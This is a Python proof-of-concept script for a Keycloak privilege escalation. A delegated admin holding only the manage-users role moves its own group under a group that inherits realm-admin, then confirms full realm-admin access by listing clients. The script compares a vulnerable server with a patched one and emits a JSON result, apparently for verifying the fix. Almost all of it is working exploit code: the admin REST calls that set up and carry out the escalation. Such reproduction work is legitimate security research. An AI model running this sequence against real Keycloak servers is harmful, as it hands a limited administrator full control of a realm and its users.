#!/usr/bin/env python3
"""CVE-2026-116468: delegated admin -> realm-admin via Keycloak group move.

Runs the same Admin REST scenario against a vulnerable (26.8.2) and a fixed
(26.8.3) Keycloak server and prints a machine-readable observation block:

    ===RESULT_JSON_BEGIN===
    {"vulnerable": {...}, "fixed": {...}}
    ===RESULT_JSON_END===

Scenario (mirrors upstream RealmAdminAccessTest
.testManageUsersAdminCannotMoveGroupUnderAdminGroup):

  * a group "admin-ancestor" carries the realm role "admin-composite", a
    composite of the realm-management client role "realm-admin";
  * "destination" is a child of "admin-ancestor" and therefore inherits it;
  * a delegated admin ("limited-admin") has only the realm-management role
    "manage-users" and is a member of the top-level group "source";
  * the delegated admin moves "source" under a harmless "ordinary-parent"
    (allowed control), then tries to move it under "destination".

Vulnerable 26.8.2 accepts the second move, so the delegated admin inherits
realm-admin and can read the realm's clients. Fixed 26.8.3 rejects it with 403
because GroupUtils.checkAdminGroupRoles() is now called before moveGroup().

Only Python's standard library is used; no pip, no secrets, no host mounts.
"""

import json
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

REALM = "poc-realm"
USERNAME = "limited-admin"
PASSWORD = "Passw0rd!"
CLIENT_ID = "admin-cli"
READY_TIMEOUT = 240.0
HTTP_TIMEOUT = 30.0


def log(message):
    print(message, file=sys.stderr, flush=True)


def http(base, method, path, data=None, token=None, form=False):
    """Return (status, headers, parsed-body); status is None on transport error."""
    url = base.rstrip("/") + path
    headers = {}
    body = None
    if data is not None:
        if form:
            body = urllib.parse.urlencode(data).encode()
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        else:
            body = json.dumps(data).encode()
            headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = "Bearer " + token

    request = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with urllib.request.urlopen(request, timeout=HTTP_TIMEOUT) as response:
            raw = response.read()
            content_type = response.headers.get("Content-Type", "")
            if raw and "json" in content_type:
                parsed = json.loads(raw)
            else:
                parsed = raw.decode("utf-8", "replace") if raw else None
            return response.status, response.headers, parsed
    except urllib.error.HTTPError as exc:
        raw = exc.read()
        try:
            parsed = json.loads(raw) if raw else None
        except ValueError:
            parsed = raw.decode("utf-8", "replace")
        return exc.code, exc.headers, parsed
    except (urllib.error.URLError, OSError) as exc:
        return None, {}, str(exc)


def expect(response, statuses, what):
    status, headers, body = response
    if status not in statuses:
        raise RuntimeError("%s: expected %s, got %s (%r)" % (what, statuses, status, body))
    return status, headers, body


def location_id(headers):
    location = headers.get("Location") or headers.get("location")
    if not location:
        raise RuntimeError("response has no Location header")
    return location.rstrip("/").rsplit("/", 1)[-1]


def wait_ready(base):
    deadline = time.time() + READY_TIMEOUT
    last = None
    while time.time() < deadline:
        status, _, body = http(
            base,
            "POST",
            "/realms/master/protocol/openid-connect/token",
            {
                "client_id": CLIENT_ID,
                "username": "admin",
                "password": "admin",
                "grant_type": "password",
            },
            form=True,
        )
        if status == 200:
            log("[+] %s is ready" % base)
            return
        last = (status, body)
        time.sleep(2)
    raise RuntimeError("%s did not become ready (last=%r)" % (base, last))


def login(base, realm, username, password):
    _, _, body = expect(
        http(
            base,
            "POST",
            "/realms/%s/protocol/openid-connect/token" % realm,
            {
                "client_id": CLIENT_ID,
                "username": username,
                "password": password,
                "grant_type": "password",
            },
            form=True,
        ),
        (200,),
        "token for %s" % username,
    )
    return body["access_token"]


def create(base, path, representation, token, what):
    status, headers, body = expect(
        http(base, "POST", path, representation, token), (201,), what
    )
    return location_id(headers)


def create_group(base, token, name, parent_id=None):
    path = "/admin/realms/%s/groups" % REALM
    if parent_id:
        path += "/%s/children" % parent_id
    group_id = create(base, path, {"name": name}, token, "create group %s" % name)
    log("[+] created group %-18s %s" % (name, group_id))
    return group_id


def run(base):
    log("=== scenario against %s ===" % base)
    wait_ready(base)

    admin = login(base, "master", "admin", "admin")

    # Version under test; asserted by verify.sh so a re-tagged image cannot pass.
    _, _, info = expect(
        http(base, "GET", "/admin/serverinfo", token=admin), (200,), "serverinfo"
    )
    version = (info or {}).get("systemInfo", {}).get("version")
    log("[+] server version: %s" % version)

    # Fresh realm even if the container was reused.
    http(base, "DELETE", "/admin/realms/%s" % REALM, token=admin)
    expect(
        http(base, "POST", "/admin/realms", {"realm": REALM, "enabled": True}, admin),
        (201,),
        "create realm",
    )

    _, _, clients = expect(
        http(
            base,
            "GET",
            "/admin/realms/%s/clients?clientId=realm-management" % REALM,
            token=admin,
        ),
        (200,),
        "realm-management client",
    )
    realm_management_id = clients[0]["id"]

    def role(name):
        return expect(
            http(
                base,
                "GET",
                "/admin/realms/%s/clients/%s/roles/%s"
                % (REALM, realm_management_id, name),
                token=admin,
            ),
            (200,),
            "role %s" % name,
        )[2]

    manage_users = role("manage-users")
    realm_admin = role("realm-admin")

    user_id = create(
        base,
        "/admin/realms/%s/users" % REALM,
        {
            "username": USERNAME,
            "enabled": True,
            "email": "limited-admin@example.test",
            "emailVerified": True,
            "firstName": "Limited",
            "lastName": "Admin",
        },
        admin,
        "create delegated admin",
    )
    expect(
        http(
            base,
            "PUT",
            "/admin/realms/%s/users/%s/reset-password" % (REALM, user_id),
            {"type": "password", "value": PASSWORD, "temporary": False},
            admin,
        ),
        (204,),
        "set delegated admin password",
    )
    expect(
        http(
            base,
            "POST",
            "/admin/realms/%s/users/%s/role-mappings/clients/%s"
            % (REALM, user_id, realm_management_id),
            [manage_users],
            admin,
        ),
        (204,),
        "grant manage-users",
    )
    log("[+] delegated admin has only realm-management/manage-users")

    # Realm role that wraps realm-admin, assigned to the administrative group.
    expect(
        http(
            base,
            "POST",
            "/admin/realms/%s/roles" % REALM,
            {"name": "admin-composite"},
            admin,
        ),
        (201,),
        "create admin-composite role",
    )
    expect(
        http(
            base,
            "POST",
            "/admin/realms/%s/roles/admin-composite/composites" % REALM,
            [realm_admin],
            admin,
        ),
        (204,),
        "compose realm-admin into admin-composite",
    )
    _, _, admin_composite = expect(
        http(base, "GET", "/admin/realms/%s/roles/admin-composite" % REALM, token=admin),
        (200,),
        "read admin-composite role",
    )
    _, _, composites = expect(
        http(
            base,
            "GET",
            "/admin/realms/%s/roles/admin-composite/composites" % REALM,
            token=admin,
        ),
        (200,),
        "read admin-composite composites",
    )
    composite_ok = any(item.get("name") == "realm-admin" for item in composites)

    admin_ancestor = create_group(base, admin, "admin-ancestor")
    destination = create_group(base, admin, "destination", admin_ancestor)
    ordinary_parent = create_group(base, admin, "ordinary-parent")
    source = create_group(base, admin, "source")

    expect(
        http(
            base,
            "POST",
            "/admin/realms/%s/groups/%s/role-mappings/realm"
            % (REALM, admin_ancestor),
            [admin_composite],
            admin,
        ),
        (204,),
        "assign admin-composite to admin-ancestor",
    )
    expect(
        http(
            base,
            "PUT",
            "/admin/realms/%s/users/%s/groups/%s" % (REALM, user_id, source),
            None,
            admin,
        ),
        (204,),
        "join delegated admin to source",
    )
    log("[+] destination inherits realm-admin through admin-ancestor")

    limited = login(base, REALM, USERNAME, PASSWORD)

    # Control: manage-users may manage groups. The baseline must be 403 so the
    # later 200 is evidence of the inherited realm-admin role, not a pre-existing
    # permission.
    baseline_status, _, _ = http(
        base, "GET", "/admin/realms/%s/clients" % REALM, token=limited
    )
    control_status, _, control_body = http(
        base,
        "POST",
        "/admin/realms/%s/groups/%s/children" % (REALM, ordinary_parent),
        {"id": source, "name": "source"},
        limited,
    )
    _, _, after_control = expect(
        http(base, "GET", "/admin/realms/%s/groups/%s" % (REALM, source), token=admin),
        (200,),
        "read source after control move",
    )
    parent_after_control = after_control.get("parentId")

    # Attack: move the group the delegated admin controls under the group that
    # grants realm-admin.
    move_status, _, move_body = http(
        base,
        "POST",
        "/admin/realms/%s/groups/%s/children" % (REALM, destination),
        {"id": source, "name": "source"},
        limited,
    )
    _, _, after_attack = expect(
        http(base, "GET", "/admin/realms/%s/groups/%s" % (REALM, source), token=admin),
        (200,),
        "read source after attack move",
    )
    parent_after_attack = after_attack.get("parentId")

    # Re-login so the token reflects the post-move role mappings.
    limited_after = login(base, REALM, USERNAME, PASSWORD)
    post_status, _, _ = http(
        base, "GET", "/admin/realms/%s/clients" % REALM, token=limited_after
    )

    observation = {
        "version": version,
        "admin_composite_contains_realm_admin": composite_ok,
        "baseline_clients_status": baseline_status,
        "control_move_status": control_status,
        "control_parent_ok": parent_after_control == ordinary_parent,
        "destination_move_status": move_status,
        "moved_under_destination": parent_after_attack == destination,
        "post_move_clients_status": post_status,
        "delegated_admin_became_realm_admin": (
            parent_after_attack == destination and post_status == 200
        ),
    }
    log("[+] baseline clients=%s control=%s attack=%s parent=%s post-clients=%s"
        % (baseline_status, control_status, move_status,
           "destination" if parent_after_attack == destination else "ordinary-parent",
           post_status))
    if move_status not in (204, 403):
        log("[!] unexpected attack response: %r" % (move_body,))
    return observation


def main():
    if len(sys.argv) != 3:
        print("usage: poc.py <vulnerable-base-url> <fixed-base-url>", file=sys.stderr)
        return 2

    result = {}
    failed = False
    for name, base in (("vulnerable", sys.argv[1]), ("fixed", sys.argv[2])):
        try:
            result[name] = run(base)
        except Exception as exc:  # noqa: BLE001 - report and let verify.sh decide
            failed = True
            result[name] = {"error": "%s: %s" % (type(exc).__name__, exc)}
            log("[!] %s scenario failed: %s" % (name, exc))
            traceback.print_exc(file=sys.stderr)

    print("===RESULT_JSON_BEGIN===")
    print(json.dumps(result, sort_keys=True))
    print("===RESULT_JSON_END===")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
